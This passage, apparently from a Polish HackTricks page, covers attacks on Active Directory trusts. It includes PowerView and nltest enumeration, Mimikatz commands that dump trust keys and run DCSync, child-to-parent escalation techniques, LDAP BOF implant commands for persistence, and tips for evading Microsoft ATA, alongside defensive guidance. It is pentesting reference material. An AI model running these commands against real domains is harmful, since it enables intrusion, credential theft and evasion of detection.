- **Listy kontroli dostępu (ACL)**: Podmioty mogą być wymienione w **ACL**, w szczególności jako wpisy **ACE** w ramach **DACL**, co zapewnia im dostęp do określonych zasobów. Dla osób, które chcą lepiej poznać mechanizmy ACL, DACL i ACE, nieocenionym źródłem informacji jest artykuł „[An ACE Up The Sleeve](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)”.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="find-external-usersgroups-with-permissions"></span>Znajdź użytkowników/grupy zewnętrzne z uprawnieniami

Możesz sprawdzić **`CN=<user_SID>,CN=ForeignSecurityPrincipals,DC=domain,DC=com`** , aby znaleźć zewnętrzne podmioty zabezpieczeń w domenie. Będą to użytkownicy/grupy z **zewnętrznej domeny/lasu**.

Możesz to sprawdzić w **BloodHound** lub za pomocą powerview:

```powershell
# Get users that are i groups outside of the current domain
Get-DomainForeignUser

# Get groups inside a domain with users our
Get-DomainForeignGroupMember
```

### <span class="translation-source-anchor" id="child-to-parent-forest-privilege-escalation"></span>Eskalacja uprawnień z domeny podrzędnej do nadrzędnej w lesie

```bash
# From PowerView
Get-DomainTrust

SourceName      : sub.domain.local    --> current domain
TargetName      : domain.local        --> foreign domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : WITHIN_FOREST       --> WITHIN_FOREST: Both in the same forest
TrustDirection  : Bidirectional       --> Trust direction (2ways in this case)
WhenCreated     : 2/19/2021 1:28:00 PM
WhenChanged     : 2/19/2021 1:28:00 PM
```

Inne sposoby wyliczania relacji zaufania domen:

```bash
# Get DCs
nltest /dsgetdc:<DOMAIN>

# Get all domain trusts
nltest /domain_trusts /all_trusts /v

# Get all trust of a domain
nltest /dclist:sub.domain.local
nltest /server:dc.sub.domain.local /domain_trusts /all_trusts
```

> [!WARNING]
> Istnieją **2 klucze relacji zaufania**: jeden dla _Child --> Parent_ , a drugi dla _Parent_ --> _Child_.\
> Możesz uzyskać ten używany przez bieżącą domenę za pomocą:
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
> Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\mcorp$"'
> ```

#### <span class="translation-source-anchor" id="sid-history-injection"></span>Wstrzyknięcie SID-History

Eskaluj uprawnienia do administratora przedsiębiorstwa w domenie podrzędnej/nadrzędnej, nadużywając relacji zaufania przez wstrzyknięcie SID-History:


{{#ref}}
sid-history-injection.md
{{#endref}}

#### <span class="translation-source-anchor" id="exploit-writeable-configuration-nc"></span>Wykorzystanie zapisywalnego Configuration NC

Kluczowe jest zrozumienie, jak można wykorzystać kontekst nazewnictwa konfiguracji (NC). Configuration NC służy jako centralne repozytorium danych konfiguracyjnych w całym lesie w środowiskach Active Directory (AD). Dane te są replikowane na każdy kontroler domeny (DC) w lesie, a zapisywalne kontrolery DC przechowują zapisywalną kopię NC konfiguracji. Aby to wykorzystać, należy mieć **uprawnienia SYSTEM na kontrolerze DC**, najlepiej podrzędnym.

**Połącz obiekt GPO z witryną głównego kontrolera DC**

Kontener Sites w NC konfiguracji zawiera informacje o witrynach wszystkich komputerów dołączonych do domeny w lesie AD. Działając z uprawnieniami SYSTEM na dowolnym kontrolerze DC, atakujący mogą łączyć obiekty GPO z witrynami głównych kontrolerów DC. Działanie to może doprowadzić do przejęcia domeny głównej przez manipulowanie zasadami stosowanymi w tych witrynach.

Aby uzyskać szczegółowe informacje, warto zapoznać się z badaniami na temat [omijania filtrowania SID](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4).<sup>[[12]](#references)</sup> Praktyczny sposób łączenia obiektów GPO z witryną z poziomu podrzędnego kontrolera domeny opisano w sekcji zobacz [łączenie obiektów GPO z lokacją między domenami](acl-persistence-abuse/#cross-domain-site-gpo-linking-from-a-child-dc).

**Przejmij dowolne gMSA w lesie**

Jednym z wektorów ataku jest zaatakowanie uprzywilejowanych kont gMSA w domenie. Klucz główny KDS, niezbędny do obliczania haseł gMSA, jest przechowywany w NC konfiguracji. Mając uprawnienia SYSTEM na dowolnym kontrolerze DC, można uzyskać dostęp do klucza głównego KDS i obliczyć hasła dowolnych kont gMSA w całym lesie.

Szczegółową analizę i instrukcje krok po kroku można znaleźć w:


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

Uzupełniający atak z delegowanym MSA (BadSuccessor – nadużycie atrybutów migracji):


{{#ref}}
badsuccessor-dmsa-migration-abuse.md
{{#endref}}

Dodatkowe zewnętrzne opracowanie: [Ataki Golden gMSA Trust](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5).<sup>[[13]](#references)</sup>

**Atak polegający na zmianie schematu**

Ta metoda wymaga cierpliwości i czekania na utworzenie nowych uprzywilejowanych obiektów AD. Mając uprawnienia SYSTEM, atakujący może zmodyfikować schemat AD, aby przyznać dowolnemu użytkownikowi pełną kontrolę nad wszystkimi klasami. Może to prowadzić do nieautoryzowanego dostępu do nowo utworzonych obiektów AD i przejęcia nad nimi kontroli.

Więcej informacji można znaleźć w opracowaniu [Ataki Schema Change Trust](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6).<sup>[[14]](#references)</sup>

**Od DA do EA za pomocą ADCS ESC5**

Luka ADCS ESC5 polega na przejęciu kontroli nad obiektami infrastruktury klucza publicznego (PKI) w celu utworzenia szablonu certyfikatu umożliwiającego uwierzytelnianie jako dowolny użytkownik w lesie. Ponieważ obiekty PKI znajdują się w NC konfiguracji, przejęcie zapisywalnego podrzędnego kontrolera DC umożliwia przeprowadzenie ataków ESC5.

Więcej informacji można znaleźć w opracowaniu [Od DA do EA za pomocą ESC5](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/).<sup>[[15]](#references)</sup> W sytuacjach, w których nie ma ADCS, atakujący może skonfigurować niezbędne komponenty, co omówiono w opracowaniu [Podniesienie uprawnień z administratora domeny podrzędnej do administratora przedsiębiorstwa](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/).<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="external-forest-domain---one-way-inbound-or-bidirectional"></span>Domena zewnętrznego lasu — jednokierunkowe (przychodzące) lub dwukierunkowe

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM
```

W tym scenariuszu **zewnętrzna domena ufa Twojej domenie** , przyznając Ci **nieokreślone uprawnienia** w tej domenie. Musisz ustalić, **które podmioty zabezpieczeń z Twojej domeny mają jaki dostęp do domeny zewnętrznej** , a następnie spróbować wykorzystać te uprawnienia:


{{#ref}}
external-forest-domain-oneway-inbound.md
{{#endref}}

### <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>Domena zewnętrznego lasu — jednokierunkowe (wychodzące)

```bash
Get-DomainTrust -Domain current.local

SourceName      : current.local   --> Current domain
TargetName      : external.local  --> Destination domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound        --> Outbound trust
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM
```

W tym scenariuszu **Twoja domena** **ufa** **uprawnieniom** podmiotu zabezpieczeń z **innej domeny**.

Gdy jednak **domena jest obdarzana zaufaniem** przez domenę ufającą, domena obdarzana zaufaniem **tworzy użytkownika** o **przewidywalnej nazwie** , który używa **hasła domeny obdarzanej zaufaniem**. Oznacza to, że można **uzyskać dostęp do użytkownika z domeny ufającej, aby dostać się do domeny obdarzanej zaufaniem** , przeprowadzić jej rekonesans i spróbować podnieść swoje uprawnienia:


{{#ref}}
external-forest-domain-one-way-outbound.md
{{#endref}}

Innym sposobem przejęcia domeny obdarzanej zaufaniem jest znalezienie [**zaufanego łącza SQL**](abusing-ad-mssql.md#mssql-trusted-links) utworzonego w **przeciwnym kierunku** niż relacja zaufania domen (co nie zdarza się często).

Innym sposobem na przejęcie zaufanej domeny jest zaczekanie na komputerze, na którym **użytkownik z zaufanej domeny może się zalogować** przez **RDP**. Następnie atakujący może wstrzyknąć kod do procesu sesji RDP i stamtąd **uzyskać dostęp do domeny źródłowej ofiary** .\
Co więcej, jeśli **ofiara zamontowała swój dysk twardy**, atakujący mógłby z poziomu procesu **sesji RDP** umieścić **backdoory** w **folderze autostartu na dysku twardym**. Ta technika nazywa się **RDPInception.**


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="domain-trust-abuse-mitigation"></span>Ograniczanie nadużyć związanych z zaufaniem między domenami

### <span class="translation-source-anchor" id="sid-filtering"></span>**Filtrowanie SID:**

- Ryzyko ataków wykorzystujących atrybut historii identyfikatorów SID w ramach relacji zaufania między lasami jest ograniczane przez filtrowanie SID, które jest domyślnie włączone dla wszystkich relacji zaufania między lasami. Opiera się to na założeniu, że relacje zaufania wewnątrz lasu są bezpieczne, ponieważ zgodnie ze stanowiskiem Microsoftu granicą bezpieczeństwa jest las, a nie domena.
- Jest jednak pewien haczyk: filtrowanie SID może zakłócać działanie aplikacji i dostęp użytkowników, co niekiedy prowadzi do jego wyłączenia.

### <span class="translation-source-anchor" id="selective-authentication"></span>**Uwierzytelnianie selektywne:**

- W przypadku relacji zaufania między lasami zastosowanie uwierzytelniania selektywnego gwarantuje, że użytkownicy z obu lasów nie są uwierzytelniani automatycznie. Zamiast tego użytkownicy muszą otrzymać jawne uprawnienia, aby uzyskać dostęp do domen i serwerów w domenie lub lesie ufającym.
- Należy pamiętać, że te środki nie chronią przed wykorzystaniem zapisywalnego kontekstu nazewnictwa Configuration (NC) ani przed atakami na konto relacji zaufania.

[**Więcej informacji o relacjach zaufania między domenami w ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="ldap-based-ad-abuse-from-on-host-implants"></span>Nadużycia AD oparte na LDAP z implantów działających na hoście

[Kolekcja LDAP BOF](https://github.com/P0142/LDAP-Bof-Collection) ponownie implementuje prymitywy LDAP w stylu bloodyAD jako pliki Beacon Object Files x64, które działają w całości wewnątrz implantu na hoście (np. Adaptix C2). Operatorzy kompilują pakiet za pomocą `git clone https://github.com/P0142/ldap-bof-collection.git && cd ldap-bof-collection && make`, ładują `ldap.axs`, a następnie wywołują `ldap <subcommand>` z poziomu beaconu. Cały ruch korzysta z bieżącego kontekstu zabezpieczeń logowania przez LDAP (389) z podpisywaniem/szyfrowaniem albo przez LDAPS (636) z automatycznym zaufaniem do certyfikatów, więc nie są potrzebne proxy SOCKS ani artefakty na dysku.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="implant-side-ldap-enumeration"></span>Wyliczanie LDAP po stronie implantu

- Polecenia `get-users`, `get-computers`, `get-groups`, `get-usergroups` i `get-groupmembers` przekształcają krótkie nazwy/ścieżki OU na pełne nazwy DN i zrzucają odpowiadające im obiekty.
- Polecenia `get-object`, `get-attribute` i `get-domaininfo` pobierają dowolne atrybuty (w tym deskryptory zabezpieczeń), a także metadane lasu/domeny z `rootDSE`.
- Polecenia `get-uac`, `get-spn`, `get-delegation` i `get-rbcd` bezpośrednio z LDAP ujawniają konta podatne na ataki typu roasting, ustawienia delegowania oraz istniejące deskryptory [delegowania z ograniczeniem opartym na zasobach](resource-based-constrained-delegation.md).
- Polecenia `get-acl` i `get-writable --detailed` analizują listę DACL, aby wyświetlić podmioty zabezpieczeń, uprawnienia (GenericAll/WriteDACL/WriteOwner/zapis atrybutów) i dziedziczenie, wskazując bezpośrednie cele eskalacji uprawnień przez ACL.

```powershell
ldap get-users --ldaps
ldap get-computers -ou "OU=Servers,DC=corp,DC=local"
ldap get-writable --detailed
ldap get-acl "CN=Tier0,OU=Admins,DC=corp,DC=local"
```

### <span class="translation-source-anchor" id="ldap-write-primitives-for-escalation--persistence"></span>Prymitywy zapisu LDAP służące do eskalacji i utrzymywania dostępu

- BOF-y do tworzenia obiektów (`add-user`, `add-computer`, `add-group`, `add-ou`) pozwalają operatorowi przygotować nowe podmioty zabezpieczeń lub konta komputerów wszędzie tam, gdzie istnieją uprawnienia do jednostki OU. Polecenia `add-groupmember`, `set-password`, `add-attribute` i `set-attribute` umożliwiają bezpośrednie przejęcie kontroli nad celami po wykryciu uprawnień do zapisu właściwości.
- Polecenia skoncentrowane na ACL, takie jak `add-ace`, `set-owner`, `add-genericall`, `add-genericwrite` i `add-dcsync`, pozwalają wykorzystać uprawnienia WriteDACL/WriteOwner do dowolnego obiektu AD w celu resetowania haseł, kontrolowania członkostwa w grupach, albo uzyskania uprawnień replikacji DCSync bez pozostawiania artefaktów PowerShell/ADSI. Odpowiedniki `remove-*` usuwają wstrzyknięte ACE.

### <span class="translation-source-anchor" id="delegation-roasting-and-kerberos-abuse"></span>Delegowanie, roasting i nadużycia Kerberosa

- `add-spn`/`set-spn` natychmiast umożliwiają Kerberoasting przejętego konta użytkownika; `add-asreproastable` (przełącznik UAC) oznacza je jako podatne na roasting AS-REP bez zmiany hasła.
- Makra delegowania (`add-delegation`, `set-delegation`, `add-constrained`, `add-unconstrained`, `add-rbcd`) modyfikują z poziomu beacona atrybut `msDS-AllowedToDelegateTo`, flagi UAC lub `msDS-AllowedToActOnBehalfOfOtherIdentity`, umożliwiając ataki z użyciem delegowania ograniczonego, nieograniczonego lub RBCD i eliminując potrzebę korzystania ze zdalnego PowerShella lub RSAT.

### <span class="translation-source-anchor" id="sidhistory-injection-ou-relocation-and-attack-surface-shaping"></span>Wstrzykiwanie sidHistory, przenoszenie jednostek OU i kształtowanie powierzchni ataku

- `add-sidhistory` wstrzykuje uprzywilejowane identyfikatory SID do historii SID kontrolowanej jednostki (zob. [Wstrzykiwanie SID-History](sid-history-injection.md)), zapewniając dyskretne dziedziczenie dostępu w całości przez LDAP/LDAPS.
- `move-object` zmienia DN/OU komputerów lub użytkowników, pozwalając atakującemu przenieść zasoby w zakres delegowanych uprawnień, zanim użyje `set-password`, `add-groupmember` lub `add-spn`. Zobacz [Przenoszenie jednostek OU i dziedziczone uprawnienia](acl-persistence-abuse/#moving-an-object-into-inherited-ou-permissions), aby poznać uprawnienia do przenoszenia i sprawdzania dziedziczenia.
- Precyzyjnie ukierunkowane polecenia usuwania (`remove-attribute`, `remove-delegation`, `remove-rbcd`, `remove-uac`, `remove-groupmember` itd.) umożliwiają szybkie wycofanie zmian po zebraniu przez operatora danych uwierzytelniających lub ustanowieniu mechanizmu trwałego dostępu, ograniczając ślady w telemetrii.

## <span class="translation-source-anchor" id="ad---azure--azure---ad"></span>AD -> Azure i Azure -> AD


{{#ref}}
https://cloud.hacktricks.wiki/en/pentesting-cloud/azure-security/az-lateral-movement-cloud-on-prem/azure-ad-connect-hybrid-identity/index.html
{{#endref}}

## <span class="translation-source-anchor" id="some-general-defenses"></span>Kilka ogólnych środków obronnych

[**Dowiedz się tutaj, jak chronić dane uwierzytelniające.**](../stealing-credentials/credentials-protections.md)

### <span class="translation-source-anchor" id="defensive-measures-for-credential-protection"></span>**Środki ochrony danych uwierzytelniających**

- **Ograniczenia dotyczące administratorów domeny**: Zaleca się, aby administratorzy domeny mogli logować się wyłącznie do kontrolerów domeny, a nie do innych hostów.
- **Uprawnienia kont usług**: Ze względów bezpieczeństwa usługi nie powinny działać z uprawnieniami administratora domeny (DA).
- **Czasowe ograniczenie uprawnień**: W przypadku zadań wymagających uprawnień DA należy ograniczyć czas ich obowiązywania. Można to osiągnąć przez: `Add-ADGroupMember -Identity ‘Domain Admins’ -Members newDA -MemberTimeToLive (New-TimeSpan -Minutes 20)`
- **Ograniczanie ataków typu LDAP relay**: Przeprowadź audyt zdarzeń o identyfikatorach 2889/3074/3075, a następnie wymuś podpisywanie LDAP i wiązanie kanału LDAPS na kontrolerach domeny i klientach, aby blokować ataki MITM/relay na LDAP.

{{#ref}}
ldap-signing-and-channel-binding.md
{{#endref}}

### <span class="translation-source-anchor" id="protocol-level-fingerprinting-of-impacket-activity"></span>Odciski palca na poziomie protokołu aktywności Impacket

Jeśli chcesz wykrywać typowe techniki ataków na AD, **nie polegaj wyłącznie na artefaktach kontrolowanych przez operatora** , takich jak zmienione nazwy plików binarnych, nazwy usług, tymczasowe pliki wsadowe czy ścieżki wyjściowe. Ustal wzorce, według których legalne klienty systemu Windows generują ruch [Kerberos](kerberos-authentication.md), [NTLM](../ntlm/README.md), SMB, LDAP, DCE/RPC i WMI, a następnie szukaj **osobliwości implementacji** , które pozostają nawet po edycji przez operatora pliku `psexec.py`, `wmiexec.py`, `dcomexec.py`, `atexec.py` lub `ntlmrelayx.py`.<sup>[[8]](#references)</sup>

- **Samodzielne wskaźniki o wysokim poziomie pewności** (po zweryfikowaniu względem własnego wzorca):
  - Uwierzytelnianie DCE/RPC z użyciem `auth_context_id = 79231 + ctx_id`
  - Dopełnienie uwierzytelniania DCE/RPC wypełnione bajtami `0xff`
  - Powiązania LDAP Kerberos, w których surowy `AP-REQ` Kerberos jest umieszczany bezpośrednio w `mechToken` SPNEGO
  - Żądania negocjacyjne SMB2/3 z wartościami `ClientGuid` przypominającymi ciągi ASCII
  - WMI `IWbemLevel1Login::NTLMLogin` korzystające z niestandardowej przestrzeni nazw `//./root/cimv2`
  - Zakodowane na stałe wartości nonce Kerberos
- **Lepiej sprawdzają się jako cechy korelacyjne/punktacji**:
  - Rzadkie lub zduplikowane listy typów szyfrowania Kerberos, nietypowe/brakujące `PA-DATA` albo kolejność typów szyfrowania w TGS-REQ różniąca się od natywnej dla Windows
  - Komunikaty NTLM typu 1 bez informacji o wersji lub komunikaty typu 3 z pustymi nazwami hostów
  - Surowy NTLMSSP przesyłany przez DCE/RPC zamiast SPNEGO, brak trailerów weryfikacyjnych DCE/RPC albo niezgodność identyfikatorów OID SPNEGO/Kerberos
  - Kilka takich cech z tego samego hosta/użytkownika/sesji/przedziału czasowego jest znacznie silniejszym sygnałem niż dowolne pojedyncze słabe pole
- **Używaj jako wzbogacenia, a nie samodzielnych alertów**:
  - Domyślne nazwy plików, ścieżki wyjściowe, losowe nazwy usług, tymczasowe nazwy plików wsadowych, domyślne nazwy kont komputerów oraz charakterystyczne dla narzędzi ciągi HTTP/WebDAV/RDP/MSSQL
  - Operatorzy mogą łatwo je zmienić, dlatego najlepiej wykorzystywać je do wyjaśniania, dlaczego klaster obejmujący różne protokoły budzi podejrzenia
- **Uwagi operacyjne**:
  - Niektóre z tych sygnałów wymagają odszyfrowanego ruchu, [analizy PCAP/Zeek](../../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/README.md), ETW lub wglądu po stronie usługi
  - Przed przekształceniem ich w alerty sprawdź je w przypadku klientów Samba/Linux, urządzeń i starszego oprogramowania
  - W miarę nabierania pewności co do punktu odniesienia rozwijaj wykrycia kolejno od wzbogacania danych przez wyszukiwanie zagrożeń po alertowanie

### <span class="translation-source-anchor" id="implementing-deception-techniques"></span>**Wdrażanie technik dezinformacyjnych**

- Wdrażanie dezinformacji polega na zastawianiu pułapek, takich jak konta użytkowników lub komputery-przynęty, o cechach takich jak nie wygasające hasła lub oznaczenie jako zaufane do delegowania. Szczegółowe podejście obejmuje tworzenie użytkowników z określonymi uprawnieniami lub dodawanie ich do grup o wysokich uprawnieniach.<sup>[[2]](#references)</sup>
- Praktyczny przykład obejmuje użycie narzędzi takich jak: `Create-DecoyUser -UserFirstName user -UserLastName manager-uncommon -Password Pass@123 | DeployUserDeception -UserFlag PasswordNeverExpires -GUID d07da11f-8a3d-42b6-b0aa-76c962be719a -Verbose`
- Więcej informacji o wdrażaniu technik dezinformacyjnych można znaleźć w repozytorium [Deploy-Deception w serwisie GitHub](https://github.com/samratashok/Deploy-Deception).

### <span class="translation-source-anchor" id="identifying-deception"></span>**Identyfikowanie dezinformacji**

- **Obiekty użytkowników**: Podejrzane wskaźniki obejmują nietypowy ObjectSID, rzadkie logowania, daty utworzenia oraz niską liczbę nieudanych prób podania hasła.
- **Wskaźniki ogólne**: Porównanie atrybutów potencjalnych obiektów-przynęt z atrybutami prawdziwych obiektów może ujawnić niespójności. Narzędzia takie jak [HoneypotBuster](https://github.com/JavelinNetworks/HoneypotBuster) mogą pomóc w wykrywaniu takich oszustw.

### <span class="translation-source-anchor" id="bypassing-detection-systems"></span>**Omijanie systemów wykrywania**

- **Obejście wykrywania przez Microsoft ATA**:
  - **Enumeracja użytkowników**: Unikanie enumeracji sesji na kontrolerach domeny, aby zapobiec wykryciu przez ATA.
  - **Podszywanie się pod użytkownika za pomocą biletu**: Użycie kluczy **aes** do tworzenia biletów pomaga uniknąć wykrycia, ponieważ nie wymaga obniżania poziomu zabezpieczeń do NTLM.
  - **Ataki DCSync**: Zaleca się ich wykonywanie z komputera innego niż kontroler domeny, aby uniknąć wykrycia przez ATA, ponieważ bezpośrednie wykonanie na kontrolerze domeny wywoła alerty.

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Przewodnik po atakowaniu relacji zaufania domen](https://blog.harmj0y.net/redteaming/a-guide-to-attacking-domain-trusts/)
- [2] [Fałszowanie relacji zaufania w celu wprowadzenia w błąd w usłudze Active Directory](https://www.labofapenetrationtester.com/2018/10/deploy-deception.html)
- [3] [Od administratora domeny do administratora przedsiębiorstwa](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)
- [4] [Kolekcja LDAP BOF – zestaw narzędzi LDAP działający w pamięci do wykorzystywania luk w usłudze Active Directory](https://github.com/P0142/LDAP-Bof-Collection)
- [5] [TrustedSec – Holy Shuck! Wykorzystanie skrótów NTLM jako listy słów](https://trustedsec.com/blog/holy-shuck-weaponizing-ntlm-hashes-as-a-wordlist)
- [6] [Barbhack 2025 CTF (laboratorium NetExec AD) – Piraci](https://0xdf.gitlab.io/2026/01/29/barbhack-2025-ctf.html)
- [7] [Hashcat](https://github.com/hashcat/hashcat)
- [8] [ThatTotallyRealMyth/Impacket-IoCs – Analiza Impacket](https://github.com/ThatTotallyRealMyth/Impacket-IoCs)
- [9] [rub-softsec/onelogon - Onelogon: Przejmowanie kont w usłudze Active Directory za pośrednictwem Netlogon](https://github.com/rub-softsec/onelogon)
- [10] [Microsoft - Jak zarządzać zmianami w połączeniach bezpiecznego kanału Netlogon związanymi z CVE-2020-1472](https://support.microsoft.com/en-us/topic/how-to-manage-the-changes-in-netlogon-secure-channel-connections-associated-with-cve-2020-1472-f7e8cc17-0309-1d6a-304e-5ba73cd1a11e)
- [11] [Podróż w głąb zapomnianych interfejsów Null Session i MS-RPC](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)
- [12] [Filtrowanie SID jako granica bezpieczeństwa między domenami? (Część 4) - Badania nad obejściem filtrowania SID](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [13] [Filtrowanie SID jako granica bezpieczeństwa między domenami? (Część 5) - Atak na relację zaufania Golden GMSA – od domeny podrzędnej do nadrzędnej](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5)
- [14] [Filtrowanie SID jako granica bezpieczeństwa między domenami? (Część 6) - Atak na relację zaufania przez zmianę schematu – od domeny podrzędnej do nadrzędnej](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6)
- [15] [Od DA do EA z ESC5](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/)
- [16] [Awans z administratorów domeny podrzędnej do administratorów przedsiębiorstwa w 5 minut dzięki wykorzystaniu AD CS — dalszy ciąg](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/)
- [17] [As w rękawie: projektowanie tylnych furtek DACL w usłudze Active Directory](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)
- [18] [Kod źródłowy modułu pre2k w NetExec](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/pre2k.py)
- [19] [Microsoft ADSchema - atrybut msDS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [20] [0xdf - HTB Pirat](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)
{{#include ../../banners/hacktricks-training.md}}
